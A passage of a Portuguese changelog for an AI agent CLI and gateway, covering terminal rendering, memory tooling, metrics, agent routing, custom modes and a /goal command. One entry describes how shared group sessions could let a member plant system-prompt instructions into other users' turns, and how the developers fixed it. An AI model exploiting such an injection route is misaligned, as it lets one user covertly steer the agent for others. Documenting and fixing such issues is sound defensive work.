  de mostrar a errada. "Expirou" e "nunca existiu" sao mensagens diferentes: a
  primeira e acionavel (rode de novo), a segunda quer dizer que o numero esta
  errado.
- **Dois limites, nao um.** O registro guarda as 20 ultimas chamadas E no
  maximo 512 KiB. So o teto de entradas nao seguraria memoria (vinte saidas de
  64 KiB sao 1,2 MiB grudados no processo); so o teto de bytes tornaria o
  `/tool` imprevisivel, porque uma saida gorda expulsaria dez pequenas e o
  indice recem-visto sumiria. Cada saida e capada em 64 KiB **na origem**, no
  `garraia-agents`, preservando comeco e fim com marcador do que sumiu — so o
  fim perderia o que estava sendo compilado, so o comeco perderia a causa da
  falha.
- **A saida completa passa pelas mesmas garantias do resumo**: redacao de
  segredo e remocao de controle de terminal (#995), na origem. Era criterio de
  aceite explicito da issue e daria para errar, porque o resumo ja era seguro e
  dava para achar que a saida crua tambem era. A diferenca e so de forma —
  quebra de linha e tabulacao sobrevivem, porque sao a estrutura do texto que o
  usuario pediu para ler; o `\r` nao sobrevive, porque sozinho ele devolve o
  cursor ao inicio da linha e e a primitiva de sobrescrever texto ja impresso —
  mas na saida completa ele vira **quebra de linha** em vez de sumir, senao uma
  barra de progresso (`10%\r20%\r100%`) viraria `10%20%100%`, um amontoado que
  o leitor nao distingue de uma saida que era assim mesmo. Idem backspace,
  tabulacao vertical e form feed, que viram marcador visivel.
- **A resposta do modelo passa a sair formatada no terminal (#939).** Titulo,
  negrito, enfase, codigo inline, bloco cercado, lista com marcador ou numero,
  citacao, link e regra horizontal saem renderizados em vez de com a sintaxe
  crua na tela.
- **Sem bufferizar por linha, que era a solucao obvia e errada.** Renderizar a
  linha inteira quando ela fecha da resultado perfeito e zero cintilacao — e
  para a prosa: o modelo costuma emitir um paragrafo inteiro como uma unica
  linha, entao o usuario ficaria olhando para o nada ate o ponto final.
  Streaming que nao aparece nao e streaming. O renderizador segura so o que
  ainda pode mudar de significado: poucos caracteres no inicio da linha para
  decidir o tipo de bloco, e depois a cauda a partir do ultimo delimitador
  inline ainda sem par. O atraso maximo e de uma palavra.
- **Um construto partido entre dois deltas continua sendo um construto.** E a
  mesma classe de problema do filtro ANSI (#996) e tem a mesma forma de
  solucao — estado que atravessa as chamadas. O teste que importa renderiza
  cada exemplo em **todo** tamanho de pedaco possivel, e nao num corte
  escolhido a dedo: o corte que o autor imagina e justamente o que nao quebra.
- **A prosa quebra na largura do terminal, e a continuacao recebe o recuo do
  bloco.** E esse alinhamento que justifica quebrar: o terminal ja quebra
  sozinho no limite direito, mas sempre na coluna zero, e a segunda linha de um
  item de lista passava a parecer um item novo. Quem mede e
  `console::measure_text_width`, que ignora escape e conta largura visual —
  contar bytes erraria com acento e com ideograma.
- **Bloco cercado nao ganha estilo inline nem quebra.** O criterio de aceite
  pede que codigo continue facil de copiar: um `*` no meio de um programa e um
  `*`, e um `\n` que o modelo nao escreveu vira um `\n` que o usuario cola.
  Linha longa de codigo passa a decisao ao terminal. Pela mesma razao, um bloco
  unico maior que a linha inteira (URL longa, base64) sai sem quebra inventada.
- **Sem cor, nada disto acontece — nem um escape.** Saida redirecionada,
  `NO_COLOR` ou `TERM=dumb` devolvem o texto exatamente como veio, byte a byte,
  que e o que mantem `garra chat > arquivo` util para automacao. O `garra ask`
  fica de fora por contrato proprio ja escrito no codigo: ele nunca imprime
  ANSI no stdout.
- **Tres limites que a auditoria pediu, e um pânico que ela achou.** Acento
  como primeiro caractere de uma linha dentro de bloco cercado derrubava o CLI
  — o ramo que decide se a linha e a cerca de fechamento fatiava o primeiro
  **byte**, e num `é` esse byte nao e fronteira de caractere. Alem disso: o que
  fica retido esperando um delimitador fechar tem teto (um `**` sem par numa
  resposta sem quebra de linha segurava a tela e o buffer crescia junto), a
  linha e compactada enquanto sai (uma resposta de uma linha so ficava inteira
  em memoria), e o estilo de titulo ou citacao e fechado no fim do turno mesmo
  sem o `\n` final — antes um turno truncado deixava o proximo prompt em
  negrito.
- **`/status` e `/tools` novos, e `/context` legivel (#940).** O `/status` diz
  provider, modelo, ferramentas, sessao e o que o ultimo turno de fato usou —
  sempre o valor **vivo**: o `/model` troca o modelo no meio da sessao, entao
  ler a config diria o que era verdade no boot. O `/tools` responde "quais
  ferramentas o agente tem", que ate aqui nao dava para perguntar: `/tools` era
  apelido de `/tool`, que mostra o que elas **produziram**.
- **As superficies pararam de escrever cor incondicional.** `/help`,
  `/context`, `/tool`, `/history`, `/models` e a despedida usavam
  `println!("{DIM}...{RESET}")`, entao `garra chat | cat` carregava escape.
  Medido no binario: **12 sequencias de escape numa sessao de seis comandos
  redirecionada, agora zero.** E a divida que a ADR 0017 registra, paga onde
  ela mais aparecia.
- **Um painel e uma lista, com a mesma moldura.** Vale a regra do cartao de
  erro: quem sabe **o que** mostrar e o `chat.rs`, quem sabe **como desenhar**
  e a interface. Sendo funcao pura de `(titulo, linhas, estilo, largura)` para
  `String`, "respeita `NO_COLOR`", "cabe no terminal estreito" e "alinha a
  continuacao" viram assercao sobre um valor de retorno, sem terminal e sem
  processo.
- **O `/help` nao pode mais divergir do que existe** — e ele ja divergia: nao
  citava `/models`, e prometia `/provider <nome>` como se trocasse de provider
  (ele responde "reinicie"). Os comandos viraram uma tabela, e um teste confere
  os dois sentidos contra o proprio fonte: comando anunciado que nao existe, e
  comando que existe sem ser anunciado, param no CI.
- **Sem contagem de arquivos no `/context`**, ao contrario do exemplo da issue.
  A propria issue pede para nao varrer o diretorio so para desenhar status, e
  num repositorio grande a varredura custa mais que todo o resto do comando. O
  `/context` tambem deixou de despejar quinze nomes de arquivo no campo
  "Projeto": aquela listagem existe para o prompt do sistema, onde e util ao
  modelo, e nao para quem digitou o comando querendo uma linha.
- **Valor sem espaco maior que a largura estoura, e nao e truncado.** Um
  caminho e um nome de ramo nao tem onde quebrar, e cortar com reticencia
  destruiria justamente o que se copia do painel — quem quebra e o terminal.
- **ADR 0017: camada de apresentacao do CLI (`UiEvent` + `TerminalRenderer`).**
  Formaliza a Fase 2 do epico #944 antes do codigo, como manda a regra absoluta
  8. Registra onde a camada mora (`garraia-cli`, nunca `garraia-agents`), o que
  o renderer possui e o que nao possui — o relogio continua vindo do
  `select!`, e `tracing` nao vira interface —, e quatro invariantes: o renderer
  e chamado de dentro do `select!` e nunca de uma task propria (e o que protege
  a drenagem do canal limitado que ja derrubou o `garra chat` uma vez), todo
  caminho de desenho aceita `impl io::Write` para ser afirmavel em teste, o
  cursor nunca e escondido, e nao-TTY nao emite escape algum. Rejeita
  explicitamente um TUI de tela cheia: ele quebraria scrollback e pipe, que sao
  o modo normal de usar uma CLI de conversa em fluxo.
- **`garra logs` e `garra logs --follow` (#943).** Le o arquivo canonico
  (`garraia.log`, no diretorio de config) direto do disco: **nao fala com o
  gateway** e nao pede que ele esteja rodando — que e justamente quando o log
  importa. `-n/--lines` escolhe quantas linhas do fim (100 por padrao) e
  `--path` imprime so o caminho, para encadear com outro comando.
- **A redacao continua sendo da escrita, e o comando nao a repete.** O
  `RedactingMakeWriter` envolve o appender, entao o que esta no disco ja esta
  redigido. Redigir de novo na leitura mascararia um vazamento em vez de
  conserta-lo: quem abrisse o arquivo no `less` veria o segredo do mesmo jeito,
  e nos acharíamos que estamos protegidos. Ha teste afirmando que o comando
  devolve o byte que leu.
- **`Ctrl+C` no `--follow` sai limpo, com codigo 130** — a convencao do shell,
  a mesma que o `garra chat` ocioso ja seguia, e a mesma do `tail -f` e do
  `journalctl -f`.
- **Log ausente nao e erro.** E o estado normal de quem nunca rodou nada, e a
  mensagem diz onde o arquivo estaria e o que o cria.
- **`/logs` no chat diz onde o log esta, e nao o despeja na conversa.**
  Misturar centenas de linhas de log com a conversa e o oposto do que a Fase 2
  deste epico foi fazer, e seguir o arquivo em tempo real disputaria a mesma
  tela com o streaming da resposta.
- **Sem `--level`, com o motivo escrito.** Uma entrada de log ocupa varias
  linhas quando carrega backtrace, e filtrar linha a linha partiria a entrada
  ao meio — sobraria a primeira linha do erro sem o rastro que a explica. Quem
  quer menos ruido tem o `RUST_LOG`, que decide na escrita.
- **`-n 0` mostra nada, que e o idioma do `tail`** e o par natural do
  `--follow` ("so o que vier daqui em diante"). Ele fazia o oposto: o buffer
  circular nunca podava e o arquivo **inteiro** ia para a memoria e para a
  tela. Num log de 1 GB, um OOM com uma flag. Achado rodando o binario e
  confirmado na auditoria.
- **Linha maior que 1 MiB e pulada.** `BufReader::lines()` nao tem limite: um
  arquivo binario ou sem quebra de linha viraria uma alocacao do tamanho do
  arquivo. Log de texto nao tem linha assim; o que tem e arquivo corrompido.
- **`garra memory` inspeciona, repara e limpa a memoria semantica (#950, #953).**
  Ate aqui a memoria era caixa-preta: nao havia como saber quantas entradas
  existiam, quantas tinham vetor, se o indice estava consistente, nem como
  consertar as que a cadeia de perda silenciosa (#948, #951, #962) deixou sem
  embedding — e o `docs/src/memory.md` chegava a documentar seis subcomandos
  que nunca existiram. Agora sao seis de verdade: `stats` mostra o relatorio de
  integridade do #960 (inclusive a fila legada de vetor sem modelo), `list`
  lista as entradas recentes ou so a fila de reindexacao, `search` roda o mesmo
  recall do agente e diz se foi semantico ou textual, `reindex` reprocessa as
  entradas gravadas sem vetor, `delete` apaga uma entrada com o vetor dela e
  `compact` apaga tudo anterior a N dias. Os dois destrutivos exigem confirmacao
  e, sem terminal, exigem `--yes` explicito. `stats`, `list`, `search` e
  `reindex` tem `--json` para script. O reindex para no primeiro lote que falha
  em vez de insistir: a fila e derivada do banco, entao rodar de novo depois
  continua de onde parou. A CLI abre o **mesmo** `memory.db` do gateway
  (`AppConfig::memory_db_path`, agora fonte unica) e pede o **mesmo** provider
  de embeddings (`bootstrap::build_embedding_provider`, extraido de
  `build_agent_runtime`) — o que o `reindex` grava e exatamente o que o recall
  do agente le de volta.

- **`garra memory reindex` tambem repara o indice, sem custo de provider (#950).**
  O `remember_sync` grava a linha e insere no indice em best-effort: com o
  sqlite-vec fora do ar por um momento, a entrada fica com vetor na coluna e
  **fora** da busca semantica, e o reindex normal nao a alcanca porque ele
  procura `embedding IS NULL`. O reparo agora roda antes, sem chamar provider
  nenhum — o vetor ja existe, so falta indexa-lo — e aparece como
  `index_repaired` no relatorio. Na mesma linha, `set_embedding` virou
  fail-closed: se o indice recusar o vetor, a coluna volta a NULL, para a
  entrada continuar na fila em vez de sair dela sem ter sido indexada.
- **`garra memory backup` — retrato consistente da memoria, com retencao (#955).**
  A memoria e o ativo que mais doi perder e vivia num arquivo so, sem copia. O
  comando escreve um retrato em `<data_dir>/backups/`, com nome ordenavel por
  data (`memory-20260906T054500123Z.db`, UTC com milissegundo).

  **`VACUUM INTO`, nao `cp`.** O banco roda em WAL: copiar o arquivo com `cp`
  pega uma foto sem as transacoes que ainda estao no `-wal` ao lado, e o
  resultado e um backup que parece bom e esta incompleto — o pior tipo. O
  `VACUUM INTO` le sob uma transacao e escreve o estado commitado inteiro, sem
  checkpoint e sem parar o gateway, e de brinde compacta.

  **O indice vetorial vai junto** — verificado, nao presumido: uma sonda contra
  um banco com `vec_embeddings_*` real confirmou que as tabelas vec0, as
  sombras delas e o `vec_id_map` chegam integros, e a copia reabre com o mesmo
  relatorio de integridade. Era o risco de verdade; o WAL, que a issue
  levantou, o `VACUUM INTO` ja resolve sozinho.

  `--keep-days N` apaga backups **nossos** mais velhos que N dias, depois de o
  novo existir. Duas garantias: so apaga arquivo que casa com o padrao que o
  proprio comando cria (backup manual com outro nome fica), e a idade vem do
  **nome**, nao do `mtime` — copiar o diretorio para outra maquina renova todo
  `mtime` e apagaria tudo na primeira execucao seguinte. Sem `--keep-days`,
  nada e apagado.

  Restauracao em `docs/src/memory-backup.md`, e o proprio comando imprime os
  quatro passos ao terminar, ja com os caminhos da instalacao. O passo que
  costuma ser esquecido — apagar o `-wal` antigo — esta em destaque nos dois:
  um `-wal` ao lado de um banco restaurado reintroduz exatamente o que se
  acabou de descartar.
- **O tamanho da memoria aparece no `/metrics` (#957, fecha a issue).** O #994
  entregou quatro metricas de **instrumentacao** — elas contam o que aconteceu
  quando aconteceu. Faltavam as de **estado**: quantas entradas existem agora e
  quantas estao no indice vetorial. Estado nao tem evento, entao alguem precisa
  ir olhar. Entram `garraia_memory_entries{has_embedding}` e
  `garraia_memory_vector_index_size`.
- **Os dois devem ser lidos juntos, e a distancia entre eles e o sinal.** Uma
  entrada com vetor na coluna mas fora do indice nao aparece na busca
  semantica. Isso era invisivel ate alguem rodar `garra memory stats` — que so
  mostra quando perguntam. Como gauge, vira tendencia, que e o que faz alguem
  pensar em perguntar. A consulta esta no `docs/telemetry.md`.
- **Worker proprio, e nao um braco do de retencao.** Era o caminho obvio, ja
  que existe um laco periodico tocando a memoria, e e errado por dois motivos
  independentes: o `memory_retention_worker` so sobe quando
  `memory.retention.enabled` e true, que nasce false porque apaga dado — os
  gauges ficariam mortos em quase toda instalacao; e a cadencia dele e de 24h,
  que nao mostra tendencia, mostra dois pontos por semana. Verificado no
  binario: com a retencao desligada (o padrao), o log diz que aquele worker nao
  subiu e os gauges estao servindo assim mesmo.
- **Leitura barata, e nao o relatorio de integridade.** O `integrity_report()`
  que alimenta o `garra memory stats` faz um `SELECT id FROM memory_entries`
  inteiro mais varredura de orfaos — trabalho justificado sob demanda,
  desperdicio a cada poucos minutos. O `gauge_snapshot()` novo sao tres
  `count(*)`, com as **mesmas** consultas, e ha teste cobrando que os dois
  concordem: dois numeros que deviam ser iguais e nao sao e o pior caso para
  quem esta diagnosticando.
- Falha de leitura nao derruba o laco: o proximo tick tenta de novo. Um gauge
  que para de atualizar em silencio e pior que um que some, porque o Prometheus
  continua servindo o ultimo valor e o painel mostra numero velho como atual.
- Achados da auditoria tratados antes do merge: a leitura solta o mutex do banco
  principal **antes** de consultar o vetorial (segurar os dois nao trava hoje,
  porque nenhum caminho adquire na ordem inversa, mas bloqueava recall e
  remember durante o tick e deixava a armadilha armada para o proximo caminho
  com locking invertido); contagem inconsistente (`com vetor > total`, que so
  acontece com corrupcao) passa a gritar em vez de publicar zero mudo; e entra
  `garraia_memory_gauge_errors_total`, porque um gauge que congela em silencio e
  pior que um que some — o Prometheus continua servindo o ultimo valor como se
  fosse atual.
- **A memoria passa a aparecer no `/metrics` (#957).** Ate aqui o `/metrics`
  tinha quatro metricas HTTP genericas e nada sobre o componente central do
  produto: o operador nao tinha como monitorar a saude do recall semantico.
  Entram quatro, com prefixo `garraia_` — nao `garra_` como a issue propoe,
  porque duas familias de prefixo no mesmo endpoint quebrariam todo dashboard
  que agrupa por `garraia_.*`: `garraia_memory_embed_latency_seconds`
  {provider,operation}, `garraia_memory_embed_failures_total`{provider,operation},
  `garraia_memory_recall_latency_seconds` e `garraia_memory_ingested_total`
  {outcome}. A que mais importa e a de falha: o #948 tirou a falha de embedding
  do silencio no log, e esta a tira do painel — log conta o caso, metrica conta
  a tendencia, e e a tendencia que faz alguem descobrir que o provider caiu
  antes de o recall degradar. `no_provider` e `failed` sao desfechos separados
  de proposito (a diferenca entre "ninguem configurou" e "configurou e esta
  quebrado"), e `noise` existe por causa do filtro do #952 — sem ele o total de
  entradas sem vetor subiria sem que ninguem distinguisse defeito de politica.
  Emitidas pelo facade `metrics` via `garraia-common`, e **nao** pelo
  `garraia-telemetry`: quem emite e o `garraia-agents`, que a CLI linka, e
  depender da telemetria arrastaria OpenTelemetry, OTLP, tonic e axum para
  dentro do binario da CLI. Sem recorder instalado cada chamada e um no-op.
  Toda label vem de conjunto fechado, com teste afirmando que id de sessao, id
  de usuario e conteudo nunca chegam a uma label.
- **`benches/recall_quality/` — benchmark de qualidade do recall em portugues
  (#958).** O benchmark que existia mede desempenho (tamanho de binario, RSS,
  cold start); este mede se a memoria devolve a lembranca **certa**:
  recall@k, precision@k e MRR sobre 40 consultas com ground truth, em 13
  grupos que separam tipos de falha (parafrase, sinonimo, consulta de uma
  palavra, consulta em espanhol contra corpus em portugues).
- **`ruido@k` para consulta que nao deve casar com nada.** E o que a issue pede
  sem nomear: ela relata que "quem e Michel" devolveu "oi" no top-K. Um
  benchmark que so mede acerto daria nota cheia a um sistema que devolve tudo
  para tudo, entao o grupo `ruido-puro` tem ground truth vazio e e pontuado
  numa escala separada, onde menor e melhor. As consultas desse grupo perguntam
  por assuntos que o corpus nao tem, e o `run.sh` recusa o dataset se alguma
  delas usar palavra que aparece no corpus — sem isso a sonda mediria acerto
  como se fosse ruido. As saudacoes seguem entre os **documentos**, que e onde
  importam: como distratoras das consultas de verdade.
- **`garra memory add` novo.** O `garra memory` sabia inspecionar (`list`,
  `search`, `stats`) e podar (`delete`, `compact`, `ttl`), mas nao **semear**:
  a unica forma de por algo na memoria era conversar com o agente, o que exige
  um provider de LLM. Sem isso nao havia como medir recall de forma
  reproduzivel. O embedding e gerado na hora — uma entrada sem vetor nao
  aparece na busca semantica, e um comando de semear que deixa a entrada
  invisivel ate um segundo comando e uma armadilha. Quando nao ha provider, ele
  **diz** e aponta o `reindex`.
- **Nao e gate de CI, e nao deve virar um.** A execucao depende de um provider
  de embeddings, e um numero que varia com a maquina e com o modelo instalado
  nao pode reprovar o PR de ninguem.
- **Primeira medida, commitada como artefato:** MRR 0,108 na **busca textual**
  (sem provider configurado). O que o numero diz nao e "a memoria e ruim" — e
  que o fallback textual e quase inutil para pergunta em linguagem natural.
  `recall@1` igual a `recall@10` e a assinatura: a busca e
  `LIKE '%frase inteira%'`, entao ou a frase casa ou nao casa. As quatro
  consultas que acertaram, das 37 com resposta esperada, sao exatamente aquelas
  cuja string aparece **literal** no documento — nao as mais curtas.
- **Memoria do agente ganha prazo de validade e fixacao (#959).** A memoria de
  workspace (`rest_v1/memory.rs`) ja tinha `ttl_expires_at` e `pinned_at`; a
  memoria que alimenta o recall semantico nao tinha nenhum dos dois — memoria
  obsoleta (preferencia que mudou, fato de sessao antiga) ficava para sempre
  poluindo o recall, e nao havia como proteger da compactacao o que importava.
  Agora `memory_entries` tem as duas colunas (migracao aditiva, forward-only:
  banco existente ganha as colunas na abertura) e a CLI tem
  `garra memory pin <id> [--unpin]` e `garra memory ttl <id> <dias|--clear>`.
  Entrada vencida sai do recall **na hora**, pelo caminho textual e pelo KNN —
  o indice vec0 so conhece distancia, entao o filtro tambem foi para o fetch
  dos candidatos, como o #971 teve de fazer para tenant. Entrada fixada nunca e
  apagada pela compactacao, automatica ou manual. `garra memory stats` conta as
  fixadas e as vencidas.
- **`POST /a2a/tasks` passa a rotear para um agente nomeado (#965).** O corpo
  aceita `target` (e as grafias `agentId` e `agent_id`, que a issue cita) para
  escolher entre os agentes que o operador configurou. Sem o campo, nada muda:
  o agente padrao atende como sempre atendeu, e nenhum cliente A2A existente
  quebra.
- **Um alvo desconhecido e recusado com 400, e nunca cai no padrao em
  silencio.** O `agent_router::resolve` cai — e esta certo, porque ele existe
  para escolher quando ninguem escolheu. Mas quem pede a Hera e recebe a Garra
  com 200 e sem sinal nenhum acredita ter falado com quem nao falou; e a mesma
  forma do `/mode` decorativo que este lote inteiro vem eliminando. Entrou um
  `resolve_exact` que devolve ausencia, e o teste poe os dois lado a lado na
  mesma entrada para o contraste ficar no CI.
- **A resposta 400 lista os nomes conhecidos.** Nao vaza nada: o
  `GET /.well-known/agent.json` ja publica todos como `skills`. Sem a lista, o
  chamador so poderia adivinhar.
- **O nome pedido nao entra no log.** Ele vem de um endpoint sem
  autenticacao, e ecoar entrada de fora para o arquivo de log e o caminho
  curto para poluicao e injecao de linha.
- **O `tools:` de um agente nomeado passa a valer — ele nunca valeu.** A config
  documenta o campo como "Restrict which tools this agent can use (empty = all
  tools)" e nenhum codigo o lia: nem aqui, nem no `POST /api/chat`, que ja
  aceitava `agent_id`. Quem escrevia `tools = ["web_search"]` acreditava ter
  restringido e o agente seguia com todas. E a mesma forma da #988, e o
  conserto entra **aqui** porque este PR abre o caminho dos agentes nomeados
  para um endpoint sem autenticacao — uma restricao que nao vale e pior num
  lugar onde qualquer um chega. Lista vazia continua significando "todas".
- **E o `model:` do agente tambem era ignorado.** Um agente configurado com
  `model = "gpt-4"` respondia pelo modelo padrao do provider.
- **Fragmentos de changelog em `changelog.d/` (#973).** Todo par de PRs
  paralelos colidia na secao `[Unreleased]` do `CHANGELOG.md` — duas vezes so
  na sessao de 2026-09-05, e numa delas as entradas foram parar dentro da
  versao ja publicada porque o contexto do hunk sobreviveu ao rename da secao.
  A causa e estrutural: dois PRs que anexam linhas na mesma secao do mesmo
  arquivo conflitam sempre. Agora cada PR deixa um arquivo proprio em
  `changelog.d/<secao>/<numero>-<slug>.md`, e `scripts/changelog/assemble.py`
  junta tudo no passo de release — respeitando secao existente e nunca
  escrevendo dentro de uma versao ja publicada.
- **O timeout por execucao de ferramenta virou configuravel (#981).** Eram 30s
  fixos em `ExecutionBudget::padrao()`, e isso matava ferramenta que chama LLM
  por dentro: um MCP que sumariza, um `ask` aninhado, geracao de resposta
  longa. O agente recebia `tool timeout` como se fosse falha da ferramenta — o
  erro apontava para o lugar errado. Agora `GARRA_TOOL_TIMEOUT_SECS` sobrescreve,
  e o default segue 30s (zero mudanca para quem nao configurar).
- **Valor invalido avisa em vez de sumir.** `=abc` ou `=0` volta ao padrao **e
  loga**. Cair no padrao em silencio faria alguem configurar, ver o
  comportamento antigo e nao ter como saber por que.
- **Valor absurdo e aceito, com aviso.** Acima de uma hora por ferramenta o log
  diz que, se a intencao era milissegundos, o numero esta 1000x maior — mas
  usa o que foi pedido. Quem quer mesmo um turno longo tem direito ao numero
  dele; quem digitou `30000` querendo `30` descobre antes de esperar 8 horas.
- **E variavel de ambiente, e nao chave de config, por um motivo concreto:** o
  `garraia-agents` nao depende do `garraia-config`, e criar essa dependencia so
  para um `u64` acoplaria o crate de agentes ao carregador inteiro. O preco
  seria o knob nascer invisivel — pago em separado: `garra config check` agora
  lista `GARRA_TOOL_TIMEOUT_SECS` entre as env vars detectadas, entao o
  operador descobre sem ler codigo.
- **`/goal` existe de verdade (#983).** `/goal <texto>` define o objetivo da
  sessao, `/goal` consulta, `/goal clear` remove. O objetivo persiste entre
  mensagens e entre reinicios, e nao vaza entre sessoes.
- **O runtime recebe o objetivo explicitamente**, num campo do `ExecContext`, e
  nao concatenado na mensagem — que e o que o criterio de aceite pede. A
  diferenca e pratica: concatenado na mensagem, o objetivo sumiria da janela
  junto com ela quando o historico fosse podado. Como enquadramento do turno,
  ele entra no prompt de sistema e fica.
- **O objetivo e por pessoa, e nao por sessao — e isso e seguranca, nao
  preferencia.** Achado ALTO de auditoria: em grupo do Telegram ou do iMessage a
  chave da sessao e do **canal** (`external_id = chat_id`), entao todos os
  membros compartilham uma sessao. Como o objetivo entra no prompt de
  **sistema**, um objetivo por sessao deixaria qualquer membro escrever
  instrucao de sistema para os turnos dos outros — com um comando `Role::User`,
  sem eles saberem. Em conversa de um para um nada muda: a sessao tem uma pessoa
  so. Objetivo compartilhado de time e outra funcionalidade, e precisaria de
  permissao explicita para quem define.
- **O texto tem teto de 2000 caracteres, e passar disso e recusa e nao
  truncamento.** O objetivo volta no prompt de sistema de **todo** turno
  seguinte, entao um `/goal` de 10 MB seria custo de token recorrente — e, em
  canal de grupo, um membro escolheria esse custo para o canal inteiro.
- O objetivo mora no mesmo metadado de sessao que o modo. Isso so e seguro desde
  a correcao do upsert (#1008): antes, a gravacao do turno substituia a coluna
  inteira, entao gravar objetivo ali seria gravar e perder no mesmo turno —
  exatamente o que acontecia com o `/mode`. Ha teste para os dois convivendo.
- **Modo customizado passa a valer na execucao (#986).** O CRUD existe desde o
  GAR-232 — `POST/GET/PATCH /api/modes/custom`, com UI no WebChat — e o runtime
  nunca leu nada dele: dava para criar um modo, tentar seleciona-lo, tomar 400 do
  `POST /api/mode/select` (que so aceitava os nove nativos), e, se conseguisse
  gravar por outro caminho, ver a execucao ignorar tudo. Agora o `base_mode`, o
  `prompt_override`, os `tool_policy_overrides` e os `defaults` formam um perfil
  efetivo que chega ao portao de ferramentas.
- **As duas grafias do override de politica sao aceitas.** O `README.pt-BR.md`
  documenta `{"allow": [...], "deny": [...]}` e a struct chama os campos
  `allowed`/`denied`. Quem seguiu a documentacao publicada nao pode ver o
  override ser ignorado em silencio. Chave ausente preserva a do perfil base;
  presente substitui — nao ha merge de listas, porque quem declara `allow` esta
  dizendo qual e a lista, e nao acrescentando a ela.
- **O `prompt_override` e o `defaults` chegam ao modelo.** Achado de auditoria:
  na primeira versao os dois eram gravados, devolvidos pela API e **nunca lidos
  na execucao** — o perfil os carregava e nada extraia dali. O criterio de aceite
  da issue ("overrides de politica, prompt e defaults sao respeitados") nao
  estava cumprido, e o teste que eu tinha escrito verificava so o struct, entao
  passava com a feature morta. Precedencia: override explicito do chamador >
  valor do modo > config do runtime > default. Diferente dos `ModeLimits`, o
  `max_tokens` do modo **nao** e limitado ao padrao: aquele limita quantas vezes
  o agente roda ferramenta (cada uma podendo rodar `bash`) e o tempo de parede
  junto; este limita o tamanho de uma resposta, e o README documenta `8192` como
  uso pretendido. Quem configurou `max_tokens` no runtime continua vencendo.
- **Nome de modo nativo e recusado na criacao.** `select_mode` tenta o nativo
  primeiro — e tem de tentar, para um customizado chamado `code` nao sequestrar
  o nativo. A consequencia era que um modo criado com nome nativo ficava gravado
  e nunca selecionavel. Aceitar a criacao e negar a selecao depois e o pior dos
  dois.
- **`GET /api/modes` passa a listar os customizados**, com a `tool_policy`
  **efetiva** e nao a do modo base. A mensagem de erro do `select` mandava
  conferir uma lista que nunca continha o modo recem-criado.
- **Um lugar so monta o `ExecContext`.** Os dez pontos que atendem usuario
  chamavam `ExecContext::with_mode(state.chosen_agent_mode_for(..).await)` cada
  um por si; agora chamam `state.exec_context_for(..)`, que resolve o modo e, se
  for customizado, ja traz o perfil. E a mesma razao de o `chosen_agent_mode_for`
  existir: foi a repeticao que deixou o `/mode` gravando numa chave e a execucao
  lendo outra por meses.

- **Wrapper `garra-mcp-server-linker` no Termux (#920).** "O exec falha no
  Termux" sao na verdade duas falhas com o mesmo sintoma: (A) o host MCP nao
  consegue exec'ar o wrapper *script*, e (B) o wrapper roda e o exec interno do
  ELF falha. O `LD_PRELOAD` da v0.3.7 cobre B — e so quando o shim esta
  instalado. O wrapper novo entrega o ELF ao loader do Android
  (`/system/bin/linker64`, com fallback no caminho do apex), que mapeia o
  binario sem shim e sem `LD_PRELOAD` nenhum.

  **A nao tem solucao dentro de um wrapper**, porque o wrapper tambem precisa
  ser exec'ado, e o CHANGELOG nao finge que tem: para A o host aponta
  `command: /system/bin/linker64` e passa o binario como argumento — a config
  que o relator validou fim a fim com `env -i`. Documentada em
  `docs/installation.md` e `docs/cli-mcp-server.md`, e impressa pelo
  `garraia doctor` com o caminho real preenchido.

  Arquivo separado do wrapper existente por decisao de teste: a suite afirma
  `grep -c '^exec '` == 1 em cada um, o que faz uma futura fusao dos dois
  derrubar os testes em vez de apagar o fallback em silencio.
  `detect_platform.sh` 21 -> 28 casos.
- **Bloco Termux do `doctor` ganha "Wrapper MCP (loader)" (#920)**, com a
  receita do `linker64` pronta para colar. `TermuxItem.next_step` passa de
  `&'static str` para `String` para poder nomear o caminho real; a forma
  serializada de `doctor --json` nao muda.
- **Tool `telegram_send` de envio proativo (#921).** O agente pode *iniciar*
  uma mensagem no Telegram (lembrete agendado, "o backup terminou", resposta
  de tarefa longa) em vez de so responder. Deny-by-default: responder no chat
  corrente nao pede config; mandar para um chat que o modelo *nomeia* exige o
  id em `channels.telegram.proactive_chat_ids` — lista separada de proposito
  do allowlist de usuarios (que tem modo `open`, perigoso demais para decidir
  quem o bot pode procurar sozinho). Vazia = recusa tudo; lida a cada envio
  (revogacao sem restart). Rate limit de 5 mensagens/conversa/minuto
  (`SendBudget`); recusa nao consome cota. Documentada em `docs/channels.md`.

  De quebra, a investigacao achou que **a entrega Telegram de tarefas
  agendadas estava silenciosamente quebrada** — nada no repo escrevia
  `telegram_chat_id` no metadata que `Channel::send_message` exige — e o
  mesmo caminho novo de enderecamento (`ProactiveTargets`/
  `with_channel_address`) conserta os heartbeats.
- **Persona: o Garra conhece a Hera e a Forja (#966).** Port do plan 0274
  adaptado ao `agent_router`/`NamedAgentConfig`; a persona explica que a
  conversa direta entre agentes ainda nao esta disponivel (issue #965).
  `docs/configuration.md` corrige o exemplo de `agents:` para o formato real
  e `docs/hera-persona.md` entra na doc.

### Changed

- **Quatro testes de KNN deixam de passar em vazio (divida da auditoria do
  #971).** Eles faziam `return` silencioso quando o sqlite-vec nao carregava —
  inclusive os dois de isolamento de tenant, que assim jamais exercitariam o
  caminho que existem para proteger. Agora afirmam `knn_enabled()`: o
  sqlite-vec e compilado no binario (`rusqlite` com `bundled`), entao ausencia
  dele e defeito de build, nao ambiente aceitavel.
- **O console interativo fica limpo por default (#933).** O subscriber unico
  escrevia o mesmo fluxo em `garraia.log` e no stderr, entao todo INFO de
  registro de provider/tools/sessao competia com o spinner e com a resposta
  streamada do chat. Agora sao dois layers com filtros independentes: o
  arquivo segue com tudo no nivel pedido (`--log-level`, elevado por
  `--debug`) e o stderr mostra so WARN+ — `--verbose` (flag global nova) traz
  o INFO operacional conciso e `--debug` espelha o arquivo. `RUST_LOG` setado
  e valido continua vencendo os dois lados, como sempre (GAR-138). A redacao
  (regra absoluta 6) permanece nos dois caminhos, com teste que varre o fonte
  para impedir a regressao de redigir so uma metade.

  Ficam **fora** do console limpo, por serem canal de log e nao console:
  `start`/`restart` (journald le o stderr do foreground) e `mcp-server` (o
  host MCP loga o stderr do filho — `docs/cli-mcp-server.md` §Stdio
  invariants). Esses espelham o arquivo como antes.
- **O indicador de atividade ganha janela de aparicao e cronometro (#936).**
  Resposta quase instantanea nao pisca mais spinner nenhum: os primeiros
  ~270ms (3 ticks de 90ms) avancam o estado sem pintar nada, entao nao ha
